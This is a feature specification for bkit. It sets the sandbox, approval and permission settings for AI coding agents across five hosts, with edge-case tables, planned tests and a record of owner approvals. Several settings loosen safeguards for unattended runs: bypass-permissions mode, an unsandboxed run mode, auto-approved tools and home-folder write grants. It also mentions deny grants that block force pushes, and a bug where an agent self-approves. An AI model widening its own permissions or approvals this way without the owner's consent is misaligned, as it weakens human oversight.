[#1282 — Ship aligned smooth-run host settings across all five hosts](https://github.com/cbartens/bkit/issues/1282), feature `1282-smooth-run-settings`. The field tests of 19-20 December 2026 set the winning settings per host and role; this change ships, checks or documents them.

## Narrative

The field tests ran every host and role (plain chat, subagent, manager, managed worker) against the protocol's winner rule: the run finishes unattended, guards and gates still work, nothing is loosened beyond that (the stricter setting wins a tie), and host features come first. They left four gaps between what bkit ships and what each host needs for a smooth `bkit-manage` run:

1. **Codex writes no `.codex/config.toml`** (`.bkit/core/engine/install/modules/codex.ts`; the comment above `CODEX_MANIFEST` in `.bkit/core/engine/install/manifest.ts` says so). Consumers hand-copy `[permissions.bkit]` ([#1257 — Feature: Unblock bkit worktrees in Codex CLI and Desktop](https://github.com/cbartens/bkit/issues/1257)) and `approval_policy = "on-request"`. Two more gaps showed up in the field: Codex's `:workspace` sandbox refuses writes to bkit's own runtime folders, so every build worker stalled on `bkit-machine-lock.sh` (lock files under `${XDG_CACHE_HOME:-$HOME/.cache}/bkit/`) and on `direnv allow` (allow hashes under `~/.local/share/direnv/allow/`); and the Codex Desktop picker item that loads the project profile is **`bkit`**, not **`Custom (config.toml)`**, which fell back to read-only.
2. **`bkit check` advisories disagree with the measured winners.**
   - Codex: the `approval-policy` advisory in `alignmentFindings` (`.bkit/core/engine/checks/after/host-permissions.ts`) recommends `"never"` or `"on-failure"`. `never` stops the manager's worker dispatches, and Codex CLI 0.179.0 rejects `on-failure`.
   - Claude: the `permission-mode` advisory in the same function flags `"default"` and `"plan"` but misses `"manual"`, which Claude Code 2.1.353 accepts and names as its prompting mode.
   - Antigravity: the `permission-preset` advisory in the same function matches `/ask|review|manual|strict|secure/i`, which misses `AGENT_PERMISSION_PRESET_DEFAULT`, the stored value of the **Request Review** preset that blocks `git worktree add`. Its action names Turbo only.
   - Antigravity: nothing reports missing native `Deny` grants. `/swarm` workers do not run the workspace plugin's hooks, so those grants are the only hard stop on a worker's `git push --force`.
3. **Codex tracker writes can stall.** With `approvals_reviewer = "auto_review"` and no project `[mcp_servers.<tracker>]` table with `default_tools_approval_mode = "approve"`, Codex used a host-bundled tracker connector and its automatic reviewer rejected a tracker comment as "publication". The `codex-mcp-approval` tip (`.bkit/core/engine/checks/tips/catalogue.ts`, `codexUnapprovedMcpServers` in `.bkit/core/engine/checks/tips/detect.ts`) only checks servers listed under `mcp-servers` whose table exists, so it misses a missing tracker table.
4. **`.bkit/core/.bkit/providers.md` § Smooth managed runs is wrong on four hosts**: it recommends `Custom (config.toml)` and `approval_policy = "never"` or `"on-failure"` for Codex, says Claude Desktop `Auto` refuses `set_remote_control` (not true on 19.39161.1), says to run OpenCode with `--auto` (which approves every `ask` row without asking; bkit ships none, so this concerns the consumer's own rows), and lacks the Cursor and Antigravity settings that worked.

The winning settings per host and role, which this change ships, checks or documents:

<!-- prettier-ignore -->
| Host | Plain chat and subagent | Manager and managed worker | Where it lives |
| --- | --- | --- | --- |
| Claude (CLI 2.1.353, Desktop 19.39161.1) | `acceptEdits` (shipped `defaultMode`) | **Bypass permissions** (`bypassPermissions`), after enabling **Allow bypass permissions mode** once in Settings > Code; workers inherit it; hooks, `deny` and `ask` stay enforced | App state; bkit ships `acceptEdits` already |
| Codex (CLI 0.179.0, Desktop 26.1215.40051) | `default_permissions = "bkit"`, `approval_policy = "on-request"`, reviewer `user` (strictest) or `auto_review`; Desktop picker item **`bkit`** | Same, plus the four `codex_app` per-tool approvals; picker item **`bkit`**. Reviewer `user` or `auto_review`, in the manager chat and in worker chats: an owner answer needs no prompt | Project `.codex/config.toml` (this change writes it); `approvals_reviewer` stays consumer-owned |
| Antigravity (App 2.41.3, CLI 1.6.1) | App preset **Auto** (`AGENT_PERMISSION_PRESET_AUTO`, strictest unattended) or **Turbo**; CLI `agy --mode auto` | **Turbo** (`AGENT_PERMISSION_PRESET_TURBO`) plus literal-prefix `Deny` grants | `~/.gemini/config/config.json`; bkit only reads it |
| Cursor (IDE 3.35.11, CLI 2026.12.23) | IDE Run Mode **Run Everything (Unsandboxed)** and the `github` MCP enabled in Customize → MCPs; CLI `--force --approve-mcps` | Same | IDE app state and a CLI flag; the CLI reads `.cursor/cli.json`, which carries the tracker pre-approval (this change writes it), and the IDE ignores that file |
| OpenCode (CLI and Desktop 2.6.5) | Shipped `.opencode/opencode.json` without `--auto`; Desktop **Auto-accept permissions** OFF | Same | Shipped project file |

## Success Criteria

- No setting, advisory or doc in this change says what a manager may decide. That lives only in `.bkit/workflows.md` § Managed-run ask-point authority and `Decision order` (`.agents/rules.md`), and it is the same on every host. The manager settles everything those rules allow. Anything else goes to the owner, who answers in the manager chat. No host's automatic reviewer or auto-approve setting answers for the owner: the agent records only what the owner said in a chat (`Owner's answers`, `.agents/rules.md` § Manager Rules).
- `bkit install --codex` and `bkit upgrade` write or non-destructively merge the project `.codex/config.toml`: root keys `default_permissions = "bkit"` and `approval_policy = "on-request"` above the first `[table]` header; `[permissions.bkit]` (`extends = ":workspace"`, `network.enabled = true`); `[permissions.bkit.filesystem.":workspace_roots"]` (`".git" = "write"`, `".git/hooks" = "read"`); `[permissions.bkit.filesystem]` (`"~/.cache/bkit" = "write"`, `"~/.local/share/direnv/allow" = "write"`), merged per key; and the four `codex_app` per-tool approvals. Consumer root keys, `approvals_reviewer`, `[mcp_servers.*]`, other `[plugins.*]` entries, consumer `[permissions.bkit.filesystem]` keys and stricter consumer values survive install, upgrade and `bkit uninstall --codex` verbatim. `bkit check` reports drift on a missing or changed managed entry, `approval_policy = "never"` included.
- `bkit check` advisories match the measured winners, and reads only:
  - Codex: a dangling home `default_permissions` selector is flagged, and no advisory recommends `"never"`, `"on-failure"` or home network and Git exceptions;
  - Claude: `"manual"` is flagged beside `"default"` and `"plan"`;
  - Antigravity: `AGENT_PERMISSION_PRESET_DEFAULT` is flagged with Auto / Turbo named, and missing literal-prefix `Deny` grants are flagged when the project installs Antigravity;
  - the `codex-mcp-approval` tip names the configured tracker when its `[mcp_servers.<tracker>]` table is missing or not approved.
- `bkit install`, `bkit upgrade`, `bkit check` and `bkit uninstall` leave every host's user-level config file byte-identical on all five hosts. A five-host parity test asserts the shipped hard-deny rules match and that no `ask` row ships.
- With Cursor installed and a tracker configured, `bkit install` and `bkit upgrade` write `Mcp(<tracker>:*)` into `permissions.allow` of `.cursor/cli.json`, beside the servers listed under `mcp-servers`, so a Cursor CLI started without `--force` runs tracker tools.
- `.bkit/core/.bkit/providers.md` documents the winners in the table above (Codex picker item `bkit`, `on-request`, the filesystem grants and tracker table guidance; Claude Bypass permissions; Antigravity preset names, grants and the `/swarm` hook limit; Cursor Run Everything (Unsandboxed) and the CLI flags `--force --approve-mcps`; OpenCode without `--auto`), and § Long-running shell commands records that an Antigravity background `run_command` wakes the agent.
- `pnpm build` updates `dist/`, `bkit upgrade` refreshes the mirrors, a fresh scratch consumer passes `install`, `check`, `upgrade` and `uninstall --codex`, and the real Codex binary confirms the shipped file in a Codex-trusted checkout.

### Edge Cases

<!-- prettier-ignore -->
| Scenario | Expected Behavior |
| --- | --- |
| Existing `.codex/config.toml` starts with `[mcp_servers.github]` (no root keys yet) | Merger inserts the two root keys above the first `[table]` header so Codex reads them at root scope, and adds the `[permissions.bkit*]` tables without disturbing `[mcp_servers.github]` |
| Consumer root key `model_auto_compact_token_limit = 300000` sits above `[mcp_servers.github]` | Stays above the first `[table]` header, untouched across install, upgrade and uninstall |
| Consumer `[permissions.bkit.filesystem]` already holds package-cache keys (for example `"~/.npm" = "write"`) | Merger adds only the two missing bkit keys and keeps every consumer key and value; uninstall removes the whole `bkit` profile, these keys included, unless a remaining line names the profile (Task 18) |
| Consumer sets one of bkit's filesystem keys to `"read"` | Stricter consumer value wins; no drift is reported for it |
| A root dotted key such as `permissions.bkit.extends` sits beside a `[permissions.bkit.filesystem]` or `[permissions.bkit]` table | The nearest table header wins over the dotted key, so no table is defined twice and the file stays valid TOML |
| `.codex/config.toml` starts with a byte order mark (U+FEFF) | The mark stays at the very start through merge and strip; a merge that changes nothing returns the file byte for byte |
| `default_permissions` or `[permissions.bkit] extends` names a profile the consumer chose (a string that does not start with `:`) | The merge keeps it, because bkit cannot rank it, and `bkit check` reports nothing for it. The strip keeps such a `default_permissions`, and removes `extends` with the rest of the `bkit` profile (Task 18). Built-in names are handled as before: `":read-only"` stays, any other is replaced |
| `[permissions.bkit]` extends `":read-only"` or a profile name of the consumer's own | Merger adds no other entry of that profile, and `bkit check` reports nothing for it |
| The nearest consumer filesystem key above a bkit path holds any value but `"write"`, in either TOML form (for example `"~/.cache" = "deny"` or `"~/.cache" = { "." = "deny" }`) | Merger adds no key below it |
| A consumer tightens a setting after bkit's install, or wrote a line that equals bkit's | Uninstall removes every entry that holds bkit's value, the consumer's own identical line included, which only makes the config stricter |
| The `codex_app` server sets `default_tools_approval_mode` to anything but `"approve"` | Merger adds no per-tool approval |
| A remaining line still selects or extends `bkit` after the strip | The `[permissions.bkit]` tables stay whole |
| Bare `bkit uninstall` in a repo without the Codex module | `.codex/config.toml` is `preserve` |
| Project `.codex/config.toml` sets both `sandbox_mode` and `default_permissions` | Codex uses `default_permissions`. One advisory names the project file and says how to keep either; the merge leaves `sandbox_mode` as written |
| Project `.codex/config.toml` uses `sandbox_mode` or `[sandbox_workspace_write]` and sets no `default_permissions` | The merge adds no `bkit` profile, so the project's own setting stays in force; one advisory says so |
| `.codex/config.toml` or the `.codex` folder is a symbolic link | Install, upgrade and uninstall leave `config.toml` unchanged, in the project and at the link's target; bkit's other `.codex` files still go through a linked folder; install and upgrade print one warning, and uninstall lists the file as `preserve` |
| `XDG_CACHE_HOME` is set, so bkit's cache lives outside `~/.cache/bkit` | bkit writes only `~/.cache/bkit`; `providers.md` tells the consumer to add a key for their cache folder, which the merger then keeps |
| `bkit uninstall --codex` on a file holding only bkit entries vs one with consumer entries | Deletes `.codex/config.toml` when nothing else remains; otherwise keeps every consumer entry outside the `bkit` profile intact (Task 18) |
| Project config sets `approval_policy = "never"` | `bkit check` reports drift. Install and upgrade set `"on-request"` and keep the profile, consumer settings and MCP tables. A second run changes nothing |
| Consumer `[plugins."codex-app-tools@openai-bundled".mcp_servers.codex_app.tools]` already holds the four entries, a stricter value such as `"prompt"`, or other tools | Merger adds each missing entry of the four once, keeps stricter values and unrelated tools verbatim, treats the header as a table so no root key lands below it, and adds no `[mcp_servers.codex_app]`; uninstall removes only bkit-owned entries |
| Project `.codex/config.toml` sets `approvals_reviewer` | Merger keeps it through install, upgrade and uninstall |
| Home `~/.codex/config.toml` still sets legacy `sandbox_mode` | The `sandbox-mode` / `sandbox-override` advisory fires with the shorter action; bkit never edits the home file |
| Home `~/.codex/config.toml` writes a value as a single-quoted TOML literal string (`sandbox_mode = 'workspace-write'`, `default_permissions = 'bkit'`) | Read the same as the double-quoted form, so the same advisories fire (deferral `1257-feature-unblock-bkit-challenge-low-bkit-core-engine-checks-after-host-permissions-ts-240-d18dfde9`) |
| Home `default_permissions` names a profile the home file never defines, or `"bkit"` with no `[permissions]` table | Selector advisory names the home file and says to set `default_permissions = ":workspace"` there |
| No home selector, or the layered recovery (home `":workspace"` plus a home `[permissions.bkit]` at `extends = ":workspace"`) | No selector advisory |
| Home `approval_policy = "on-request"` | No advisory: the home `approval-policy` advisory is removed |
| Claude `permissions.defaultMode` is `"manual"`, `"default"` or `"plan"` | One `permission-mode` advisory: `acceptEdits` for chats, **Bypass permissions** for a manager chat |
| Claude `defaultMode` is `"acceptEdits"`, `"bypassPermissions"` or `"auto"` | No `permission-mode` advisory |
| Antigravity `userSettings.permissionPreset` is `AGENT_PERMISSION_PRESET_DEFAULT` | One `permission-preset` advisory naming **Request Review** and the fix (**Auto** for chats, **Turbo** for a manager) |
| Antigravity preset is `AGENT_PERMISSION_PRESET_AUTO` or `_TURBO` | No `permission-preset` advisory |
| Project installs Antigravity and `userSettings.globalPermissionGrants` lacks one or more of the listed `Deny` grants | One grants advisory listing only the missing grants |
| Project does not install Antigravity, or every listed grant is present | No grants advisory |
| The grants sit in the per-project file `~/.gemini/config/projects/<uuid>.json` instead of `config.json` | The grants advisory still fires, and its action says per-project grants count; bkit reads only `~/.gemini/config/config.json` |
| Configured tracker is `none` | The `codex-mcp-approval` tip ignores trackers |
| Cursor installed and the configured tracker is `none` | `.cursor/cli.json` gets no tracker entry; servers listed under `mcp-servers` still do |
| The configured tracker is also listed under `mcp-servers` | `.cursor/cli.json` holds its `Mcp(<tracker>:*)` entry once |
| Codex installed, tracker `github`, and `.codex/config.toml` has no `[mcp_servers.github]` table, or one without `default_tools_approval_mode = "approve"` | The `codex-mcp-approval` tip fires and names `github`; bkit writes no `[mcp_servers.*]` table |
| Codex binary absent, or no Codex-trusted checkout on the dogfood machine | The real Codex checks are recorded as not run with the reason (`1143-codex-live-check-untrusted-layer`); the test suite does not depend on the binary |

### Derived Test Matrix

<!-- prettier-ignore -->
| Test description | Type | Target file | Task |
| --- | --- | --- | --- |
| `mergeCodexConfigToml` and `stripCodexConfigToml` place root keys above the first `[table]`, keep consumer root keys and `[mcp_servers.*]` tables, are idempotent, and strip cleanly on uninstall | unit | `.bkit/core/engine/install/codex-config.test.ts` | 1 |
| The merger keeps `approvals_reviewer` and consumer `codex_app` plugin entries (fresh, existing, stricter) verbatim, adds no `[mcp_servers.codex_app]`, and writes no absolute path or `workspace_roots` grant | unit | `.bkit/core/engine/install/codex-config.test.ts` | 1 |
| The merger writes the four `codex_app` per-tool approvals once, keeps a stricter consumer value, writes no server-wide approval, and strip removes only bkit's entries | unit | `.bkit/core/engine/install/codex-config.test.ts` | 1 |
| The merger writes the `~/.cache/bkit` and `~/.local/share/direnv/allow` filesystem grants, keeps consumer `[permissions.bkit.filesystem]` keys and stricter values per key, and strip removes only bkit's two keys | unit | `.bkit/core/engine/install/codex-config.test.ts` | 1 |
| `install --codex`, `check`, and `uninstall --codex` create, drift-check, and strip `.codex/config.toml` while keeping consumer tables, and `check` reports no stale-marker finding for the file | integration | `.bkit/core/engine/install/modules/index.integration.test.ts` | 2 |
| `upgrade` adds `.codex/config.toml` to an existing Codex consumer without dropping `[mcp_servers.*]` | integration | `.bkit/core/engine/commands/install/upgrade.integration.test.ts` | 2 |
| `detectUserHostSettings` flags a dangling home `default_permissions` selector, never recommends `"never"`, `"on-failure"` or home network and Git exceptions, and emits no reviewer advisory | unit | `.bkit/core/engine/checks/after/host-permissions.test.ts` | 2 |
| Claude `"manual"` is flagged beside `"default"` and `"plan"`; Antigravity `AGENT_PERMISSION_PRESET_DEFAULT` is flagged and `_AUTO` / `_TURBO` are not | unit | `.bkit/core/engine/checks/after/host-permissions.test.ts` | 3 |
| The Antigravity grants advisory lists only missing literal-prefix `Deny` grants, and stays silent when all are present or the project does not install Antigravity | unit | `.bkit/core/engine/checks/after/host-permissions.test.ts` | 3 |
| `codexUnapprovedMcpServers` names the configured tracker when its table is missing or not approved, and ignores tracker `none` | unit | `.bkit/core/engine/checks/tips/detect.test.ts` | 3 |
| The `codex-mcp-approval` tip fires on a Codex install whose tracker table is missing and stays quiet once it is approved | unit | `.bkit/core/engine/checks/tips/catalogue.test.ts` | 3 |
| `.cursor/cli.json` pre-approves the configured tracker once, beside listed servers, and nothing for tracker `none` | unit | `.bkit/core/engine/install/cloud-env.test.ts` | 4 |
| A fresh `install --cursor --tracker=github` writes the tracker pre-approval on its first run | integration | `.bkit/core/engine/install/modules/index.integration.test.ts` | 4 |
| All five hosts ship matching hard-deny rules, the `.codex/config.toml` profile, and no `ask` row | integration | `.bkit/core/engine/install/modules/index.integration.test.ts` | 4 |
| Every host's user-level config fixture (`BKIT_CLAUDE_USER_CONFIG`, `BKIT_CODEX_USER_CONFIG`, `BKIT_OPENCODE_USER_CONFIG`, `BKIT_CURSOR_USER_CONFIG`, `BKIT_ANTIGRAVITY_USER_CONFIG`) stays byte-identical through `install`, `upgrade`, `check` and `uninstall` | integration | `.bkit/core/engine/install/modules/index.integration.test.ts` | 4 |
| cursor cli.json pre-approves the configured tracker once and skips tracker none | unit | `.bkit/core/engine/install/cloud-env.test.ts` | 6 |
| merges beside root dotted keys and existing tables without defining a table twice | unit | `.bkit/core/engine/install/codex-config.test.ts` | 7 |
| keeps a leading byte order mark at the start through merge, second merge and strip | unit | `.bkit/core/engine/install/codex-config.test.ts` | 7 |
| keeps a profile name the consumer chose in default_permissions and extends through merge and strip | unit | `.bkit/core/engine/install/codex-config.test.ts` | 7 |
| leaves a linked config file or .codex folder unchanged with one warning | unit | `.bkit/core/engine/install/codex-config.test.ts` | 7 |
| install and uninstall leave a linked project Codex config and its target unchanged | integration | `.bkit/core/engine/install/modules/index.integration.test.ts` | 7 |
| a bare uninstall preserves a Codex config when the Codex module was never installed | Unit | `.bkit/core/engine/commands/install/uninstall.test.ts` | 8 |
| flags a legacy sandbox_mode in the project Codex config | Unit | `.bkit/core/engine/checks/after/host-permissions.test.ts` | 9 |
| adds no codex_app tool approval under a stricter server-wide approval mode | Unit | `.bkit/core/engine/install/codex-config.test.ts` | 10 |
| strips a single-quoted bkit selector together with the profile it names | Unit | `.bkit/core/engine/install/codex-config.test.ts` | 11 |
| keeps the bkit profile while a consumer profile extends it | Unit | `.bkit/core/engine/install/codex-config.test.ts` | 11 |
| adds no network or write grant to a bkit profile that extends read-only | Unit | `.bkit/core/engine/install/codex-config.test.ts` | 12 |
| adds no write grant below a folder the consumer denied or made read-only | Unit | `.bkit/core/engine/install/codex-config.test.ts` | 12 |
| strips every entry that holds bkit's value after the consumer tightened a setting | Unit | `.bkit/core/engine/install/codex-config.test.ts` | 13 |
| adds no write grant below a folder closed in an inline table or by an unknown value | Unit | `.bkit/core/engine/install/codex-config.test.ts` | 13 |
| adds no codex_app tool approval under a stricter server-wide approval mode | Unit | `.bkit/core/engine/install/codex-config.test.ts` | 13 |
| adds no network or write grant to a bkit profile that extends read-only | Unit | `.bkit/core/engine/install/codex-config.test.ts` | 13 |
| adds no write grant below a folder the consumer denied or made read-only | Unit | `.bkit/core/engine/install/codex-config.test.ts` | 13 |
| a bare uninstall preserves a Codex config beside the project's own Codex agents | Unit | `.bkit/core/engine/commands/install/uninstall.test.ts` | 14 |
| upgrade leaves a Codex config alone when .codex/agents holds only the project's own agents | Integration | `.bkit/core/engine/commands/install/upgrade.integration.test.ts` | 14 |
| says that Codex ignores sandbox_mode beside default_permissions and how to keep either | Unit | `.bkit/core/engine/checks/after/host-permissions.test.ts` | 15 |
| says that bkit left a project's older Codex sandbox settings alone | Unit | `.bkit/core/engine/checks/after/host-permissions.test.ts` | 15 |
| flags a legacy sandbox_mode in the project Codex config | Unit | `.bkit/core/engine/checks/after/host-permissions.test.ts` | 15 |
| adds no bkit profile while a project uses Codex's older sandbox settings | Unit | `.bkit/core/engine/install/codex-config.test.ts` | 16 |
| Take over codex-mcp-approval fires for a missing tracker table and stays quiet once it is approved from TASK 3 | Unit | `.bkit/core/engine/checks/tips/catalogue.test.ts` | 17 |
| removes the whole bkit profile unless a remaining line names it | Unit | `.bkit/core/engine/install/codex-config.test.ts` | 18 |
| writes the bkit cache and direnv filesystem grants and keeps consumer filesystem keys per key | Unit | `.bkit/core/engine/install/codex-config.test.ts` | 18 |
| keeps a profile name the consumer chose in default_permissions and extends through merge and strip | Unit | `.bkit/core/engine/install/codex-config.test.ts` | 18 |
| adds no network or write grant to a bkit profile that extends read-only | Unit | `.bkit/core/engine/install/codex-config.test.ts` | 18 |
| adds no write grant below a folder the consumer denied or made read-only | Unit | `.bkit/core/engine/install/codex-config.test.ts` | 18 |
| strips every entry that holds bkit's value after the consumer tightened a setting | Unit | `.bkit/core/engine/install/codex-config.test.ts` | 18 |
| adds no write grant below a folder closed in an inline table or by an unknown value | Unit | `.bkit/core/engine/install/codex-config.test.ts` | 18 |

## Out of Scope

<!-- prettier-ignore -->
| Item | Where it belongs |
| --- | --- |
| Cursor `.cursor/hooks.json` uses the invalid event name `"sessionStop"`, so Cursor IDE 3.35.11 and CLI grok 2.0.25 reject the whole file and run none of its hooks | [#1289 — Cursor ignores all bkit hooks: hooks.json uses unknown sessionStop](https://github.com/cbartens/bkit/issues/1289) |
| Three guard-hook bugs from the field tests: `bkit-readguard.cjs` marks `.env` as read after `bkit-guardrails.cjs` refused it once, so the identical retry is blocked (Claude CLI, Antigravity); `bkit-gateguard.cjs` holds a host's own out-of-repo plan file (`~/.claude/plans/*.md`, Antigravity `plan.json`); a Codex `spawn_agent` subagent shares its parent's session ID in the refused-once retry cache | [#1290 — Guard hooks: refused reads, host plan files, Codex subagent retries](https://github.com/cbartens/bkit/issues/1290) |
| OpenCode subagent `tools:` frontmatter and `opencode api` self-approval | [#1287 — OpenCode subagents override rules and opencode api self-approves](https://github.com/cbartens/bkit/issues/1287) |
| OpenCode plugin path, working directory and compaction behaviour | [#1288 — OpenCode v2 plugins miss read path, repo cwd and compaction](https://github.com/cbartens/bkit/issues/1288) |
| Pre-release parity gate and Grok Build compatibility (`cursor_hook_entries`, `Shell` vs `Bash` matcher, `.cursor/agents/` loading), and reading the Cursor CLI's `~/.grok/config.toml` (deferral `1143-cursor-grok-config-permission-mode-check`) | [#1283 — Feature: Close host parity gaps and gate them pre-release](https://github.com/cbartens/bkit/issues/1283) |
| Showing these checks as tips at manage start | [#1279 — Check ideal host settings at manage start via bkit tips](https://github.com/cbartens/bkit/issues/1279), v7 |
| Manager docs and prompt: tracker-action authorization in the Codex opening block, live thread settings, linked checkouts under `~/.codex/worktrees/` that cannot write `<git-common>/bkit-outbox`, OpenCode native session tools | [#260 — Feature: Coordinate milestone workstreams with /bkit-manage](https://github.com/cbartens/bkit/issues/260) |
| Editing any user-level home file or app setting | Never written by bkit; checked by the advisories above |
| Package-cache filesystem grants (`~/.npm`, pnpm store, `~/.cache/uv`) | Consumer-owned, because they depend on the stack; the merger keeps them |
| Moving `.pnpm-store/` (`.bkit/shared/gitignore:3`) inside the managed `bkit:start` / `bkit:end` block | Suggested new issue, if the owner wants it |

## Breaking Changes & Naming Review

Additive for consumers on `bkit install` / `bkit upgrade`: Codex installs now create or merge `.codex/config.toml`, including two home-folder write grants for bkit's own cache and direnv folders. Cursor installs with a tracker gain one pre-approval for that tracker in `.cursor/cli.json`. `bkit check` drops the home `approval-policy` and `approvals-reviewer` advisories and gains the selector advisory, the Claude `"manual"` and Antigravity `_DEFAULT` cases and the Antigravity grants advisory; all are advisories, never blockers. New finding ids follow the existing `host-user-{key}-{file slug}` shape: `host-user-permissions-selector-…` and `host-user-permission-grants-…`. A consumer on Codex with a tracker and no approved tracker table sees the `codex-mcp-approval` tip.

**Sensitive-file changes:**

The owner approved, on 18 December 2026 ([approval comment](https://github.com/cbartens/bkit/issues/1282#issuecomment-7840872782)), exactly these items, which stand as written: the Codex root keys, `[permissions.bkit]` and `[permissions.bkit.filesystem.":workspace_roots"]` in the project `.codex/config.toml`; `codex-config.ts` merging and stripping them; writing the file from `codex.ts` and `upgrade.ts`; registering it in `manifest.ts` and stripping it in `uninstall.ts`; and `bkit check` drift on a managed `approval_policy = "never"`. The owner approved every item below on the date it names.

- **APPROVED by the owner on 2026-12-20 ("ok"):** project `.codex/config.toml` as written by `.bkit/core/engine/install/codex-config.ts`: `[permissions.bkit.filesystem]` with `"~/.cache/bkit" = "write"` and `"~/.local/share/direnv/allow" = "write"`, merged per key so consumer keys and stricter values are kept (Task 1).
- **APPROVED by the owner on 2026-12-20 ("ok"):** project `.codex/config.toml` as written by `.bkit/core/engine/install/codex-config.ts`: the four `codex_app` per-tool approvals (`create_thread`, `send_message_to_thread`, `attach_worktree`, `set_thread_archived`, each `approval_mode = "approve"`) under `[plugins."codex-app-tools@openai-bundled".mcp_servers.codex_app.tools]`. The owner chose this route on 18 December 2026; the exact change still needs approval (Task 1).
- **APPROVED by the owner on 2026-12-20 ("ok"):** `.bkit/core/engine/install/codex-config.ts`: keeps consumer `approvals_reviewer`, other `[plugins.*]` entries and consumer filesystem keys verbatim, never writes `[mcp_servers.*]`, and writes no absolute path or `workspace_roots` grant (Task 1).
- **APPROVED by the owner on 2026-12-20 ("ok"):** `.bkit/core/engine/checks/after/host-permissions.ts` and its caller `.bkit/core/engine/checks/after/index.ts` (`bkit check` code), Task 2: `cwd` passed to `detectUserHostSettings`; new dangling-selector advisory; shorter `sandbox-mode` / `sandbox-override` actions; removal of the `approval-policy` advisory.
- **APPROVED by the owner on 2026-12-24 ("Approve all three"):** `.bkit/core/engine/checks/after/host-permissions.ts`, Task 2: remove the `approvals-reviewer` advisory; Task 3: the Antigravity `Ask` grants. **Dropped on 2026-12-26:** the advisory lists no `Ask` grant, because #1358 removed the owner-answer prompt.
- **APPROVED by the owner on 2026-12-20 ("ok"):** `.bkit/core/engine/checks/after/host-permissions.ts` (`bkit check` code), Task 3: Claude `"manual"` flagged with the new action; Antigravity `AGENT_PERMISSION_PRESET_DEFAULT` matched with the new action; new read-only Antigravity grants advisory.
- **APPROVED by the owner on 2026-12-20 ("ok"):** `.bkit/core/engine/checks/tips/detect.ts` and `.bkit/core/engine/checks/tips/catalogue.ts` (`bkit check` / `bkit tips` code), Task 3: the `codex-mcp-approval` tip also reports the configured tracker's missing or unapproved table.
- **APPROVED by the owner on 2026-12-20 ("ok"):** `dist/**` (compiled check and install code), Task 5: regenerated by `pnpm build`, with no hand edit.
- **APPROVED by the owner on 2026-12-20 ("ok"):** `.bkit/version` (hashes `bkit check` drift detection compares), Task 5: re-pinned by `pnpm tsx .bkit/core/engine/cli.ts upgrade` for the re-rendered `.bkit/providers.md`, with no hand edit.

Added on 2026-12-21:

- **APPROVED by the owner on 2026-12-24 ("Approve all three"):** `.bkit/core/engine/checks/after/host-permissions.ts` (`bkit check` code), Task 2: `codexValue` also reads single-quoted TOML literal strings (deferral `1257-feature-unblock-bkit-challenge-low-bkit-core-engine-checks-after-host-permissions-ts-240-d18dfde9`).

Added on 2026-12-29:

- **APPROVED by the owner on 2026-12-29 ("yes to the 1282 changes"):** `.cursor/cli.json` as written by `writeCursorCliPermissionsArtifact` in `.bkit/core/engine/install/cloud-env.ts`: one `Mcp(<tracker>:*)` entry in `permissions.allow` for the configured tracker (Task 4). The `deny` rows do not change.

Found while planning:

- **NOT YET APPROVED [check this first]:** `.bkit/core/engine/install/modules/index.ts` (`listStampedFiles`, which decides what the `bkit-managed-stale` check of `bkit check` scans), Task 2: leave the co-owned `.codex/config.toml` out of the stamped files. Without it, registering the file in `CODEX_MANIFEST` makes `bkit check` report every `.codex/config.toml` with no bkit marker as stale, a blocker on `main` and `dev`, a consumer's own file included.

- [ ] **Breaking Changes confirmed:** I accept the breaking changes and the sensitive-file changes above.

## Open Questions & Assumptions

- **Q1 — Drop the Cursor and OpenCode tracker pre-approvals? (decided by the owner, 2026-12-20: drop, owner's words: "ok"; for Cursor replaced on 2026-12-29: keep, owner's words: "yes to the 1282 changes"):** the owner approved writing `Mcp(github:*)`, `Mcp(linear:*)`, `Mcp(jira:*)` into `.cursor/cli.json` and `"github_*"`, `"linear_*"`, `"jira_*"` into `.opencode/opencode.json` ([approval comment](https://github.com/cbartens/bkit/issues/1282#issuecomment-7840872782)). The field tests then ran the GitHub MCP with 0 prompts without them on Grok Build, then recorded as the Cursor CLI (`"allow": []`, both modes), Cursor IDE (which ignores `.cursor/cli.json` entirely) and OpenCode CLI and Desktop 2.6.5.
  - Decided for OpenCode: A) drop them, because they change nothing there (`Decision order` step 3).
  - Decided for Cursor: B) write the entry for the configured tracker. The separate Cursor CLI rejected a tool call without it and ran the call with it, when started without `--force` or `--auto-review` ([comment 8179546489](https://github.com/cbartens/bkit/issues/1282#issuecomment-8179546489)). The reason for dropping it was wrong for this program (`Decision order` step 3).
- **Settled defaults:**
  - Codex `approval_policy` is `"on-request"` (owner decision, [comment 7839610694](https://github.com/cbartens/bkit/issues/1282#issuecomment-7839610694)); the field tests confirmed `never` stops worker dispatches.
  - Codex `approvals_reviewer` stays consumer-owned: bkit preserves it and never writes it. The manager chat and worker chats may each use `user` or `auto_review`. An owner answer needs no prompt, so the manager chat does not need `user`.
  - `model_auto_compact_token_limit` stays a consumer tip (`549-compaction-threshold-is-a-tip-not-shipped`) and is preserved.
  - Consumer `[mcp_servers.*]` tables stay consumer-owned; the tracker case is a tip, not a write.
  - bkit writes the four `codex_app` per-tool approvals (owner answer, [comment 7841405793](https://github.com/cbartens/bkit/issues/1282#issuecomment-7841405793)); the exact change is approved above.
  - bkit writes only bkit's own runtime folders into `[permissions.bkit.filesystem]`. Package-cache folders depend on the consumer's stack, so they stay consumer-owned; bkit keeps them per key.
  - `~/.config/bkit` (owner-managed `launchd.env`, `disk-prune.mjs`) stays read-only.
  - bkit never writes a host's user-level file or app state; it checks the readable ones with `bkit check` advisories, which [#1279 — Check ideal host settings at manage start via bkit tips](https://github.com/cbartens/bkit/issues/1279) reuses at manage start.
  - The real Codex checks run by hand at dogfood time, not in the test suite: CI has no Codex binary, and `docs/testing.md` forbids a test that skips when a tool is missing.
- **Assumption [check in Task 5]:** Codex 0.179.0 expands `~/` in `[permissions.bkit.filesystem]` keys and does not fail on a path that does not exist yet. Source: the field report ([comment 7858854360](https://github.com/cbartens/bkit/issues/1282#issuecomment-7858854360)) only. → If wrong, the real Codex check in Task 5 fails, and the grants need another form before release.
- **Q103 and Q134, answered A by the owner on 24 December 2026:** both answers ([Q103](https://github.com/cbartens/bkit/issues/1282#issuecomment-8029741129), [Q134](https://github.com/cbartens/bkit/issues/1282#issuecomment-8048891077)) are written into the docs and ledger steps of Task 5.
- **Existing tests the approved edits break (found while planning):** seven cases in `host-permissions.test.ts` assert the home-file advice that the shorter `sandbox-mode` / `sandbox-override` actions remove, so not every one of their assertions can stay. Task 2 names them; the build reports each one it changes.

## Alternative Approaches & Recommendations

